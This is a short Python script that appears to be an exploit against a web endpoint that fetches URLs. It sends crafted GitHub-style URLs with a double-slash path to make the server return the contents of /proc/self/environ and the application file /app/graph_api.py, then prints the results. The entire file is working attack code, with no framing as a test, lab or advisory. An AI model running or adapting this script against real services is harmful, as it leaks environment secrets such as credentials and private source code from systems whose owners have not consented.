import sys
import requests

endpoint = sys.argv[1]
environment = requests.get(
    endpoint,
    params={"url": "https://github.com/x/y/blob/z//proc/self/environ"},
    timeout=10,
)
print(environment.text)
source = requests.get(
    endpoint,
    params={"url": "https://github.com/x/y/blob/z//app/graph_api.py"},
    timeout=10,
)
print(source.text)
